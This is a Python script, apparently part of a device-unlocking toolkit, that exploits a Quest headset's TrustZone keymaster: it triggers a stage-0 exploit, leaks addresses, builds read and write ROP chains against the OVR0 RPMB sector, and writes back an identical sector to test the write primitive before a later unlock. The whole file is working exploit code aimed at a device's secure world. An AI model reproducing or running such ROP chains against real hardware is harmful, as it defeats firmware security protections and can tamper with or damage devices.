#!/usr/bin/env python3
"""Stage-2.5: exercise the real OVR0 keymaster WRITE ROP with identical bytes.

This sends the exact write chain used by the unlock, but the replacement
sector is byte-for-byte the original OVR0 sector.  Therefore flags remain
0x1c and the unlock state does not change.  It validates that the write
primitive, RPMB auth write, readback and keymaster health work on 488 before
committing the 0x1c -> 0x1d -> 0x1f writes.

The script reboots afterwards to reset the transient keymaster state.
"""
import os
import struct
import sys
import time
import traceback

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, 'src')
if SRC not in sys.path:
    sys.path.insert(0, SRC)

import rop_unlock
import unlock_core


def main():
    log = print
    dev = unlock_core.QuestDevice(log)
    dev.wait_for_device(timeout=30)
    dev.ensure_root()
    rop_unlock.init_tw(os.path.join(dev.res, 'tw'))
    from ovr_rop_chains import build_ovr_inb, RSP_SZ

    rpmb_pre = dev.el1_rpmb_dump()
    flags_pre = struct.unpack_from('<I', rpmb_pre, 0x1808)[0]
    log('[*] EL1 RPMB OVR0 flags before=%#x' % flags_pre)
    if flags_pre != 0x1c:
        raise SystemExit('expected locked flags 0x1c; refusing no-op write test')
    tcp = None
    try:
        tcp = dev.start_cc_passthrough(unlock_core.PORT)
        hit = rop_unlock.do_stage0(tcp, log)
        log('[+] stage0 hit: %r' % hit)
        if not rop_unlock.health(tcp):
            raise RuntimeError('keymaster unhealthy after stage0')
        info = rop_unlock.get_leak(tcp, expect=hit)
        s_after, q_leak = info['S_after'], info['q_leak']
        km_base, cm_base, srv, p0, p1 = (hit['km_base'], hit['cm_base'], hit['srv'], hit['P0'], hit['P1'])

        # read-only cross-check (same as stage 2)
        kb_r = rop_unlock.fresh_kb(tcp)
        inb_r, _ = build_ovr_inb('read', kb_r, p0, p1, srv, km_base, cm_base, s_after,
                                 q_leak=q_leak, exit_mode='mink')
        sr, st, _, rsp_r = tcp.raw_req(0x2109, bytes(inb_r[4:]), RSP_SZ)
        if sr != 0 or st != 0:
            raise RuntimeError('read chain failed: sr=%#x st=%#x' % (sr, st))
        if rsp_r[0x400:0x2400] != rpmb_pre[0x1800:0x3800]:
            raise RuntimeError('read chain BTMK != EL1 dump')
        log('[+] pre-write read cross-check OK')

        sector0 = bytearray(rpmb_pre[0x1800:0x1a00])
        if bytes(sector0) != rsp_r[0x400:0x600]:
            raise RuntimeError('EL1 sector0 != ROP readback sector0')
        if bytes(sector0)[:4] != b'OVR0' or int.from_bytes(sector0[4:8], 'little') != 0xa28:
            raise RuntimeError('bad OVR0 header')
        if struct.unpack_from('<I', sector0, 8)[0] != 0x1c:
            raise RuntimeError('OVR0 flag != 0x1c before write test')
        log('[*] staging IDENTICAL OVR0 sector (flags remain 0x1c) for write ROP...')

        kb_w = rop_unlock.fresh_kb(tcp)
        inb_w, _ = build_ovr_inb('write', kb_w, p0, p1, srv, km_base, cm_base, s_after,
                                 q_leak=q_leak, sector_new=bytes(sector0),
                                 sector_orig=bytes(sector0), exit_mode='mink')
        sr, st, _, rsp_w = tcp.raw_req(0x2109, bytes(inb_w[4:]), RSP_SZ)
        w0_wr = struct.unpack_from('<I', rsp_w, 0x30)[0]
        w0_rb = struct.unpack_from('<I', rsp_w, 0x38)[0]
        rb_w = rsp_w[0x400:0x2400]
        h_after = rop_unlock.health(tcp)
        rpmb_post = dev.el1_rpmb_dump()
        el1_slice = rpmb_post[0x1800:0x3800]
        flags_post = struct.unpack_from('<I', rpmb_post, 0x1808)[0]
        el1_ok = el1_slice == rpmb_pre[0x1800:0x3800]
        rop_ok = rb_w == rpmb_pre[0x1800:0x3800]
        log('[*] write ROP: sr=%#x st=%#x w0_wr=%#x w0_rb=%#x health=%s flags_post=%#x' %
            (sr, st, w0_wr, w0_rb, h_after, flags_post))
        log('    ROP readback == original BTMK slice: %s; EL1 slice unchanged: %s' % (rop_ok, el1_ok))
        if not (sr == 0 and st == 0 and w0_wr == 0 and w0_rb == 0 and h_after and rop_ok and el1_ok and flags_post == 0x1c):
            raise RuntimeError('NO-OP OVR0 WRITE CHECK FAILED')
        log('[+] NO-OP OVR0 WRITE ROP CHECK PASSED: write primitive works; flags remain 0x1c')
    except Exception:
        traceback.print_exc()
        raise
    finally:
        if tcp is not None:
            tcp.close()
        try:
            dev.stop_cc_passthrough()
        except Exception:
            pass

    # The keymaster command-manager state is transiently modified.  Reboot to
    # reset it before any further live test (same requirement as after stage 2).
    log('[*] rebooting to clear transient keymaster state...')
    dev._run_adb(['reboot'], timeout=20)
    time.sleep(5)
    dev.serial = None
    try:
        dev.wait_for_device(timeout=240)
    except Exception:
        raise SystemExit('did not see Android boot after no-op write test')
    deadline = time.time() + 120
    while time.time() < deadline:
        if dev.getprop('sys.boot_completed') == '1':
            log('[*] Android booted after no-op write test')
            break
        time.sleep(3)
    else:
        raise SystemExit('Android did not reach boot_completed after no-op write test')
    log('[*] done; verify flags with preflight_488.py --skip-leak')


if __name__ == '__main__':
    main()
